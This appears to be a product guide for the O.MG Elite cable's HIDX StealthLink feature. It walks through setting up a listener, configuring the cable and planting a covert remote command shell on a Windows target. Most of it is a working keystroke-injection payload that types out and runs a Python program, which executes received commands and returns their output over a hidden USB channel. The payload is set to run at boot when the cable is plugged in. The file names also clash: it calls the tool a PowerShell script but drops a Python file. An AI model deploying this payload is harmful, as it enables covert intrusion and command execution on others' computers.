# HIDX StealthLink - Windows PowerShell Interactive Shell

- [HIDX StealthLink - Windows PowerShell Interactive Shell](#hidx-stealthlink---windows-powershell-interactive-shell)
  - [1. Getting Started](#1-getting-started)
  - [2. Deploy the Universal Python Listener the follow these steps:](#2-deploy-the-universal-python-listener-the-follow-these-steps)
    - [Information Gathered:](#information-gathered)
  - [3. Configuring the O.MG Device](#3-configuring-the-omg-device)
    - [Information Gathered:](#information-gathered-1)
    - [Example of configuration section available on Elite Devices:](#example-of-configuration-section-available-on-elite-devices)
  - [4. The Payload](#4-the-payload)
    - [DuckyScript Ready Payload](#duckyscript-ready-payload)
    - [Setting up the payload](#setting-up-the-payload)
  - [5. Preparing the Host](#5-preparing-the-host)
  - [6. Running the Payload on the Target Machine](#6-running-the-payload-on-the-target-machine)
  - [7. (Optional) If you run into problems](#7-optional-if-you-run-into-problems)
  - [8. Connecting to the shell](#8-connecting-to-the-shell)
  - [9. Launching Shell Again](#9-launching-shell-again)
  - [Screenshots of Usage](#screenshots-of-usage)
    - [HIDX StealthLink PowerShell Code Successfully Launching](#hidx-stealthlink-powershell-code-successfully-launching)
    - [Remote Shell in Action](#remote-shell-in-action)


## 1. Getting Started
 - Required is an O.MG Elite Device with v.3+ firmware, otherwise these features will not be available. 
 - You *must* have a target host that can listen for the StealthLink connection 
 - The O.MG Elite device must be flashed and configured to run in `Station` mode, [instructions can be found here](https://github.com/O-MG/O.MG-Firmware/wiki#flash-the-omg-device).


## 2. Deploy the Universal Python Listener the follow these steps:
 - We will be using a Linux Host we will be using `Ubuntu 22.04` for this guide. 
   - Installing or setting up a Linux system is not covered here. 
   - You may use A VPS as well if desired.
   - *The tool can be installed on Windows, but that is not covered here.*
 - Make sure the desired port can be used. _You may need to adapt your firewall settings_
    For example if we use TCP Port 1234, you could do:
    ```bash
    iptables -I INPUT -m tcp -p tcp --dport 1234 -j ACCEPT
    ```
- Ensure Python3 and screeen is installed by doing:
  ```bash
  apt update
  apt install -y python3 python3-pip screen
  ```
- Confirm Python3 is installed and version is **greater or equal to 3.8**:
  ```bash
  $python3 --version
  Python 3.11.4
  ```
- Download the Universal Python Client Listener named `stealthlink-client-universal.py` from the [O.MG Firmware Repo HIDX Folder](https://github.com/O-MG/O.MG-Firmware/tree/beta/tools/HIDX/python).
  - Note: To Download directly to your server click `Raw` you will directed to the raw github content page: `https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-client-universal.py`. Copy this URL
  - On the Linux system you will be using type the following
    ```bash
    wget https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-client-universal.py
    ```
- Once you've downloaded the Universal Client, it is time to launch it. Start by opening screen by typing the command:
  ```bash
  screen
  ```
- Once screen is launched it will open a new shell type the following:
  ```bash
  python3 stealthlink-client-universal.py 0.0.0.0 1234
  ```
  Note: This instructs the client to listen on all addresses on port TCP 1234

- If successful, the listener should be running and you are able to interact with clients once they connect. You should see the following message if successfully launched
  ```
  Server Listening on 0.0.0.0:1234
  ```
  Once a client connects you should see:
  ```
  Client connected from 1.2.3.4:37481
  ```
### Information Gathered:

Make sure to copy the IP address of the system! 

## 3. Configuring the O.MG Device
- Browse the web administration page and navigate to the ⛭Settings menu and select `USB` tab
- Take note of the VID and PID values you assigned to your device, as you will need them in a moment. 
_Note: Default is Vendor ID is `D3C0` and Product ID is `D34D`_
-  Scroll down to the HIDX Settings section and configure the desired IP and Port. Use the  IP of the device Linux system created above.
_Note: You must use a valid IPv4 address and TCP Port which the O.MG device can connect to_
- Click the "Change Settings" button
- Toggle on `HIDX TCP`
- Toggle on `HIDX AutoStart at Boot`

**Your cable is configured for "HIDX Stealth Link: Covert Proxy" usage...**

### Information Gathered: 

Ensure you copy the VENDOR and PRODUCT IDs! 

### Example of configuration section available on Elite Devices:

![OMG Settings HIDX Options](https://i.imgur.com/mv6c8g0.png)

## 4. The Payload


There are multiple ways to deploy or deliver the payload to the target host, described here is taking the script and converting it to DuckyScript3-Style Syntax. . Our proof of concept, written in PowerShell, can be downloaded here [`win-hidshell.ps1 PoC`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/powershell/win-hidshell.ps1). Other methods such as `Invoke-WebRequest` can be used to download the payload but are not covered here. 

### DuckyScript Ready Payload

```
DUCKY_LANG us
FUNCTION WIN_WRITEFILE()
DELAY 1000
GUI r
DELAY 1000
STRINGLN cmd
DELAY 1000
STRINGLN del %USERPROFILE%\#VAR1
STRINGLN notepad.exe&&exit
DELAY 2000
END_FUNCTION

FUNCTION WIN_SAVEANDSTARTCMD()
DELAY 2000
CTRL s
DELAY 2000
ALT n
DELAY 2000
STRING %USERPROFILE%\#VAR1
DELAY 2000
ENTER
DELAY 1000
GUI r
STRING cmd
DELAY 1000
ENTER
DELAY 2000
STRINGLN python3 %USERPROFILE%\#VAR1
END_FUNCTION

DELAY 2000
WIN_WRITEFILE(stealthlink-host-universal.py)
STRINGLN_BLOCK
# NOTE: This is a POC only
# mischief gadgets, wasabi 2023
# This is a POC
# X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*
##### 
##### NOTE: THIS REQUIRES pyusb and libusb (either via pip3 install libusb_package or libusb1.0 library on your system)
#####

import os
import sys
import string
import select
import pkgutil
import usb.core as uc
import usb.util as uu
import importlib
import argparse

from datetime import datetime

# CHANGE THESE TO YOUR CABLES VID AND PID

from pprint import pprint

class HIDX():
    def __init__(self,vid=None,pid=None,debug=False,sbuff=8,rbuff=8):
        # device information and endpoints
        self.vid = None
        self.pid = None
        self.int = None
        self.dev = None
        self.dev_backend = None
        self.reattach = False
        self.cfg = None
        self.debug = debug
        # set sizes
        self.read_buff_size = rbuff
        self.write_buff_size = sbuff
        # code handlers for errors and messages
        self.send_buff = []
        self.recv_buff = []
        self.read_errors = 0
        self.write_errors = 0
        # start things if we need...
        if vid and pid:
            setup = self.setup_dev(vid=vid,pid=pid)
            self.vid = vid
            self.pid = pid
            if self.debug:
                self.find_devs()
            if not setup:
                print("Failed to initalize.")
                sys.exit(1)         
        else:
            print("No VID or PID Provided")
            self.find_devs()
            
        
    def display_dev(self,vid=None,pid=None):
        if not vid and not pid:
            hvid = hex(self.vid)
            hpid = hex(self.pid)
        else:
            hvid = hex(vid)
            hpid = hex(pid)
        return f"VendorID={hvid} ({vid}), ProductID={hpid} ({pid}). [R:{self.read_buff_size}/S:{self.write_buff_size}]"


    def do_cmd(self,cmd):
      debug_send = False
      if debug_send:
         print(f"CMD = {cmd}")
         dt = datetime.now().strftime("%M:%S.%f")
         user_input = f"HST {dt}\n"
         return user_input
      else:
         c = os.popen(cmd)
         r = c.read()
      return r
    
    def find_devs(self):
        dev = None
        try:
            dev = uc.find(find_all=True)
            self.dev_backend = "pyusb"
        except uc.NoBackendError:
            if pkgutil.find_loader('libusb_package'):
                libusb_package = importlib.import_module('libusb_package')
                self.dev_backend = "libusb_package"
                dev = libusb_package.find(find_all=True)
            else:
                print("No suitable backend was found. Attempted to use libusb (pyusb) and libusb_package+pyusb. ")
                return False
        if dev:
            print("Detecting Available USB Devices:")
            for cfg in dev:
                print('\tUSB Device Found: VendorID=' + hex(cfg.idVendor) + ' & ProductID=' + hex(cfg.idProduct) + '\n')
            print("\n")
        else:
            print("Unable to enumerate available USB Devices. Likely permissions issues!")
    
    def setup_dev(self,vid,pid):
        dev = None
        dev_id = self.display_dev(vid,pid)
        if self.debug:
            print(f"Attempting to find Device: {dev_id}")
        try:
            dev = uc.find(idVendor=vid, idProduct=pid)
            pprint(dev)
            self.dev_backend = "pyusb"
            if self.debug:
                print("Using pyusb+libusb")
        except uc.NoBackendError:
            if pkgutil.find_loader('libusb_package'):
                libusb_package = importlib.import_module('libusb_package')
                self.dev_backend = "libusb_package"
                dev = libusb_package.find(idVendor=vid, idProduct=pid)
                if self.debug:
                    print("Using pyusb+lisbusb_package")
            else:
                print("No suitable backend was found. Attempted to use libusb (pyusb) and libusb_package+pyusb. ")
                return False
        if not dev:
            print(f"Could not find device: {dev_id}")
            return False
        self.reattach = False
        try:
            if hasattr(dev,"is_kernel_driver_active") and dev.is_kernel_driver_active(2):
                self.reattach = True
                dev.detach_kernel_driver(2)
        except NotImplementedError:
            pass
        self.cfg = dev.get_active_configuration()
        self.int = self.cfg.interfaces()[2]
        self.dev = dev
        print(f"Found and Connecting to Device: {dev_id}")
        return True

    def pad_input(self,input_str, left_pad=False, right_pad=False, chunk_size = 8):
        if left_pad and right_pad:
            raise Exception("Cannot add padding on both the left and right side!")
        # default to right pad
        if not left_pad and not right_pad:
            right_pad = True
        padding_length = (chunk_size - (len(input_str) % chunk_size)) % chunk_size
        padded_str = None
        if isinstance(input_str, bytes):
            input_str = self.decode_msg(input_str)
        if right_pad:
            padded_str = input_str + ' ' * padding_length    
        if left_pad:
            padded_str = ' ' * padding_length + input_str
        return padded_str

    def split_output(self,message,chunk_size=8):
        chunks = []
        for i in range(0,len(message),chunk_size):
            raw_message = message[i:i+chunk_size]
            padded_message = self.pad_input(raw_message,right_pad=True)
            chunks.append(padded_message)
        return chunks
    

    def write(self,msg=None, buffer_limit=8):
        endpoint = self.int.endpoints()[1]
        error = False
        start_buffer_size = len(self.send_buff)
        write_bytes = 0
        if msg:
            self.send_buff=self.send_buff+self.split_output(bytes(msg,'utf-8'),chunk_size=buffer_limit)
        if self.debug:
           print(f"Msg:{msg} = {self.send_buff}")
        if len(self.send_buff)>0:
            try:
                part = b""
                if len(self.send_buff)>0:
                    part = self.send_buff.pop(0)
                endpoint.write(part)
                write_bytes = len(part)
                end_buffer_size = len(self.send_buff)
                if self.debug:
                   print(f"Write Buffer: ob:{start_buffer_size},wb:{write_bytes},eb:{end_buffer_size}")
            except Exception as e:
                print(f"Error in write, {e}")
                error = True
        return error, write_bytes


    def _read(self, buffer_limit=8,report_size=8,timeout=200):
        endpoint = self.int.endpoints()[0]
        res = None
        error = False
        raw_message = b""
        recv_packets = 0
        recv_bytes = 0
        try:
            remainder = buffer_limit+report_size*2
            while (remainder > report_size):
                if self.debug:
                    print("In _read loop...")
                remainder -= report_size
                rawdata = bytes(self.dev.read(endpoint.bEndpointAddress, report_size, timeout)).rstrip(b"\x00")
                procdata = b""
                for _r in rawdata:
                    if 32 <= _r <= 126 or _r in [10]:
                        procdata+=chr(_r).encode()
                raw_message+=procdata
                #print(f"{remainder}/{report_size} = {procdata}")
                recv_packets += 1
                recv_bytes += len(rawdata)
        except uc.USBTimeoutError:
            pass
        except uc.USBError:
            print("Lost device, must attempt to reconnect.")
            #self.reattach=True
            #self.setup_dev(self.vid,self.pid)
            error = True
            pass # for now so we just time out eventually
        # do a decode
        if recv_packets>0:
            data_str = ""
            for c in raw_message:
                data_str += chr(c)
            res = data_str
        else:
            pass

        return error, recv_packets, recv_bytes, res
        
    def read(self, retries=1):
        raw_message = b""
        empty_message = 0
        error = False
        recv_bytes=0
        recv_packet=0
        while retries>0:
            if self.debug:
                print("In read loop...")
            try:
                error, recv_packet, recv_byte, raw_data = self._read(
                    buffer_limit=(self.read_buff_size*4),
                    report_size=self.read_buff_size
                )
                recv_bytes+=recv_byte
                recv_packet+=recv_packet
                if error:
                    print("! Error detected in read()")
                    return raw_message
                if recv_byte == 0:
                    retries-=1
                else:
                    print("Test Byte")
                    raw_message+=bytes(raw_data,'utf-8')
                    break
            except:
                error=True
                retries-=1
        if self.debug:
            print("debug: listening for data")
        return error, recv_packet, recv_bytes, raw_message

    def setWriteBuffSize(self,size):
        self.write_buff_size = size
        return size
    
    def setReadBuffSize(self,size):
        self.read_buff_size = size
        return size    

    def decode_msg(self,data):
        content = None
        try:
            content = data.decode('utf-8')
        except UnicodeDecodeError:
            content = data.decode('latin-1')
        return content 

    def start(self,max_errors=5):
        iter = 1
        clear_errcnt = 0 
        while self.write_errors < max_errors and self.read_errors < max_errors:
            result = None
            read_error, recv_packet, recv_bytes, raw_message = self.read()
            
            if self.debug:
                print("In main loop...")
            
            if read_error:
                self.read_errors+=1
            else:
                if recv_bytes > 0 and len(raw_message)>1:
                    commands = raw_message.decode("utf-8").rstrip().replace("\\n","\n").split("\n")
                    for command in commands:
                        if self.debug:
                            print("In command loop...")
                        result = None
                        cleaned_command = command.rstrip().replace("\n","").replace("\r","").rstrip().strip()
                        if self.debug:
                            print(f"RECV: '{cleaned_command}'\n")
                        try:
                            result = self.do_cmd(cleaned_command)
                        except Exception as e:
                            print(f"error! {e}")
                        if result and self.debug:
                            print("Got new data!")
                        if result:
                            result = result + "\x07\x17\x00\x00"
                        write_error,send_bytes = self.write(result,self.write_buff_size)
                        if write_error:
                            self.write_errors+=1
            result=None
            write_error,send_bytes = self.write(result,self.write_buff_size)
            if write_error:
                self.write_errors+=1      
            iter += 1
            if (clear_errcnt > 24):
                self.read_errors = 0
                self.write_errors = 0
    
    def send(self,message,max_errors=5):
        iter = 1
        clear_errcnt = 0 
        write_error,send_bytes = self.write(message,self.write_buff_size)
        self.write_errors =+ 1
        if self.debug:
            print("Sending message: %d" % len(message))
        while len(self.send_buff)>0 and (self.write_errors < max_errors and self.read_errors < max_errors):
            result = message
            write_error,send_bytes = self.write(None,self.write_buff_size)
            if write_error:
                self.write_errors+=1      
            iter += 1
            if (clear_errcnt > 24):
                self.read_errors = 0
                self.write_errors = 0
        if self.write_errors>2:
            print(f"Send incomplete. Total errored packets: {self.write_errors}")
        else:
            print("Send Complete")

if __name__ == "__main__":

    def clean_id(inmsg):
        hexstr = "0x"+str(inmsg).lower().replace("0x","")
        return int(hexstr,16)
    

    def read_stdin():
        content = None
        # to work around certain windows errors that may pop up
        try:
            if not sys.stdin.isatty():
                data = sys.stdin.buffer.read().strip()
                if data:
                    try:
                        # Try decoding using 'utf-8'
                        content = data.decode('utf-8')
                    except UnicodeDecodeError:
                        # If 'utf-8' decoding fails, try 'latin-1'
                        content = data.decode('latin-1')
        except:
            pass
        return content  
        
    parser = argparse.ArgumentParser(description="HIDUniversal Tool")

    parser.add_argument("--vid", type=str, default="0xd3c0", help="Specify vid parameter")
    parser.add_argument("--pid", type=str, default="0xd34d", help="Specify pid parameter")
    parser.add_argument("--debug", action="store_true", help="Enable debug mode")
    parser.add_argument("--readbuff", type=int, help="Specify read buffer size",default=8)
    parser.add_argument("--sendbuff", type=int, help="Specify send buffer size",default=8)

    args = parser.parse_args()
    debug = False
    if args.debug:
        debug=True
        print("Starting Up...")
    
    hdx = HIDX(vid=clean_id(args.vid),pid=clean_id(args.pid),rbuff=int(args.readbuff),debug=debug,sbuff=int(args.sendbuff))
    stdin_data = read_stdin()
    if stdin_data:
        if debug:
           print("In STDIN Mode")
        hdx.send(stdin_data)
    else:
        if debug:
            print("In Interactive Shell Mode")
        hdx.start()
END_STRINGLN
WIN_SAVEANDSTARTCMD(stealthlink-host-universal.py)
```


### Setting up the payload

- Copy the payload from the above section "DuckyScript Ready Payload" into the O.MG Device's Payload tab.
- Click the  `File Menu` in the bottom left of the Payload editor and select from the dropdown `payload1`. 
- Click `Save`
- Once saved toggle the `Run This Payload At Boot` toggle to enable it to run when the cable is plugged in.  
## 5. Preparing the Host

- On the target host open up PowerShell as Administrator 
- Run the command `Set-ExecutionPolicy -ExecutionPolicy Unrestricted`
- This will allow any scripts to run on the system. 

## 6. Running the Payload on the Target Machine

- Have the target machine be logged in to an Administrator account (for proof-of-concept purposes)
- Plug the O.MG and wait a few seconds 
- If successful, you should see a monentary flash of windows as the payload saves the contents and runs it. 
- This will drop the powershell script in `%USERPROFILE%\win-hidxshell.ps1`, if you want to launch this again, you can directly call this command. 

## 7. (Optional) If you run into problems

- If you run into issues at this step go to the O.MG Web Interface and open the `Payload Editor`, from there open the `File Menu`, and load `payload1`. 
- Once the payload is loaded, press `Run`. 
- Look for any errors in the O.MG UI. 
- If errors are found consult the troubleshooting document of the HIDX StealthLink documentation. If no errors are found, you may need to consult #omg-support on Discord for more help.

For the best experience with our provided PoC, HIDX Stealth Link Remote Shell utilizes our custom, standardized [`Universal Python listener`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/python/universal-hidxcli.py). This Python3 tool allows the operator to setup a TCP listener that properly processes incoming and outgoing messages to an O.MG Elite Device via Stealth Link messages.

## 8. Connecting to the shell

- Once the payload has been exceuted on the target host, go back to the listener host as describe in step 2.
- If successful, the listener should be running and you are able to interact with clients once they connect. You should see the following message if successfully launched
  ```
  Server Listening on 0.0.0.0:1234
  ```
  Once a client connects you should see:
  ```
  Client connected from 1.2.3.4:37481
  ```
- You now may run PowerShell commands on the host
- For example some commands you can run:
  ```
  ifconfig
  whoami
  gci
  ```

## 9. Launching Shell Again

- The StealthLink Shell will stay active and blocking until either the system is rebooted or the O.MG Device is unplugged. If you want to reset the session or terminate it you can simply unplug the cable.
- If you want to launch it again without replaying the whole payload you can simply open PowerShell as an Administrator and run 
  ```powershell
  Import-Module - .\win-hidexfil.ps1
  HIDXShell
  ```
- This will launch the shell again in this current session. 

## Screenshots of Usage

### HIDX StealthLink PowerShell Code Successfully Launching

![HIDXshell powershell](https://imgur.com/bdykYWh.png)

Notice the "Ready to receive commands" message

### Remote Shell in Action 


![Py execution](https://imgur.com/G6EN61d.png)


If everything went successful, and the listener has a connection to the O.MG device, Powershell commands and syntax can now be used to interact with the system remotely.

_Keep in mind: A network connection is only established between your host and the OMG device, slow connections may be expected. The target system does not need any network connection at all._
